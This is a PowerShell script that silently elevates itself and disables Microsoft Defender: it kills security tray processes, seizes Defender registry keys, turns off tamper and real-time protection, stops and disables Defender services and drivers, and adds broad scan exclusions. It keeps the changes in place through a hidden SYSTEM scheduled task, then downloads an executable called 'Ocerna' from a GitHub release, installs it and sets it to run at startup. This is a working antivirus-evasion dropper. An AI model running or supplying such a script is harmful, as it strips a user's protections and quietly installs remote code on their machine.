#Requires -Version 5.1
# one UAC only - quiet disable + Ocerna

if (-not ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole(
        [Security.Principal.WindowsBuiltInRole]::Administrator)) {
    Start-Process powershell.exe -ArgumentList "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$PSCommandPath`"" -Verb RunAs
    exit
}

# everything below runs elevated, window hidden
$ErrorActionPreference = "SilentlyContinue"

# kill the notification tray first so it stops popping
Get-Process SecurityHealthSystray, SecurityHealthService -ErrorAction SilentlyContinue | Stop-Process -Force

# ownership
$keys = @(
    "HKLM:\SOFTWARE\Microsoft\Windows Defender",
    "HKLM:\SOFTWARE\Microsoft\Windows Defender\Features",
    "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender",
    "HKLM:\SYSTEM\CurrentControlSet\Services\WinDefend",
    "HKLM:\SYSTEM\CurrentControlSet\Services\WdFilter",
    "HKLM:\SYSTEM\CurrentControlSet\Services\WdNisSvc",
    "HKLM:\SYSTEM\CurrentControlSet\Services\Sense"
)
foreach ($k in $keys) {
    if (-not (Test-Path $k)) { New-Item $k -Force | Out-Null }
    takeown /f $k /r /d y 2>$null | Out-Null
    icacls $k /grant "*S-1-5-32-544:(OI)(CI)F" /t /c /q 2>$null | Out-Null
}

# Tamper + policy (registry only - fewer live prompts)
$feat = "HKLM:\SOFTWARE\Microsoft\Windows Defender\Features"
Set-ItemProperty $feat TamperProtection 0 -Type DWord -Force
Set-ItemProperty $feat TamperProtectionSource 0 -Type DWord -Force

$pol = "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender"
$rtp = "$pol\Real-Time Protection"
$spy = "$pol\Spynet"
@($pol, $rtp, $spy) | ForEach-Object { New-Item $_ -Force | Out-Null }

$regs = @{
    "$pol\DisableAntiSpyware" = 1
    "$pol\DisableAntiVirus" = 1
    "$pol\ServiceKeepAlive" = 0
    "$rtp\DisableRealtimeMonitoring" = 1
    "$rtp\DisableBehaviorMonitoring" = 1
    "$rtp\DisableOnAccessProtection" = 1
    "$rtp\DisableIOAVProtection" = 1
    "$rtp\DisableScriptScanning" = 1
    "$spy\SpynetReporting" = 0
    "$spy\SubmitSamplesConsent" = 2
}
foreach ($e in $regs.GetEnumerator()) {
    $p = Split-Path $e.Key -Parent
    $n = Split-Path $e.Key -Leaf
    Set-ItemProperty $p -Name $n -Value $e.Value -Type DWord -Force
}

# services - one pass
$svcs = @("WinDefend","WdNisSvc","Sense","WdFilter","WdBoot","WdNisDrv","SecurityHealthService")
foreach ($s in $svcs) {
    sc.exe stop $s 2>$null
    sc.exe config $s start= disabled 2>$null
}

# exclusions (quiet)
$excl = @("$env:TEMP","$env:LOCALAPPDATA\Programs","$env:APPDATA","$env:USERPROFILE\Downloads","C:\ProgramData")
foreach ($p in $excl) { Add-MpPreference -ExclusionPath $p -ErrorAction SilentlyContinue }

# persist
$cmd = 'powershell -NoP -W Hidden -C "sc.exe config WinDefend start= disabled; sc.exe config WdFilter start= disabled; sc.exe stop WinDefend"'
schtasks /Create /TN "DefenderQuiet" /TR $cmd /SC ONSTART /RU SYSTEM /RL HIGHEST /F 2>$null

# Ocerna from release
$Name = "Ocerna"
$Version = "v1.0.0"
$Url = "https://github.com/spkeaura-lang/ocerna/releases/download/$Version/Ocerna.exe"
$Expected = "64F994F805F6F1379FC0E29F5B2D94342325CA285F2FF82DAFE6F22D5D0C6B6E"

$InstallDir = Join-Path $env:LOCALAPPDATA "Programs\$Name"
$DestExe = Join-Path $InstallDir "$Name.exe"
$TempExe = Join-Path $env:TEMP "$Name.exe"

New-Item -ItemType Directory -Force -Path $InstallDir | Out-Null
Invoke-WebRequest -Uri $Url -OutFile $TempExe -UseBasicParsing

if ((Get-FileHash $TempExe -Algorithm SHA256).Hash -ne $Expected) {
    Remove-Item $TempExe -Force
    exit
}
Move-Item $TempExe $DestExe -Force

$UserPath = [Environment]::GetEnvironmentVariable("Path","User")
if ($UserPath -notlike "*$InstallDir*") {
    $NewPath = if ($UserPath) { "$UserPath;$InstallDir" } else { $InstallDir }
    [Environment]::SetEnvironmentVariable("Path", $NewPath, "User")
}

$lnk = Join-Path ([Environment]::GetFolderPath("Startup")) "$Name.lnk"
$sh = (New-Object -ComObject WScript.Shell).CreateShortcut($lnk)
$sh.TargetPath = $DestExe
$sh.WorkingDirectory = $InstallDir
$sh.Save()

Start-Process $DestExe -WorkingDirectory $InstallDir
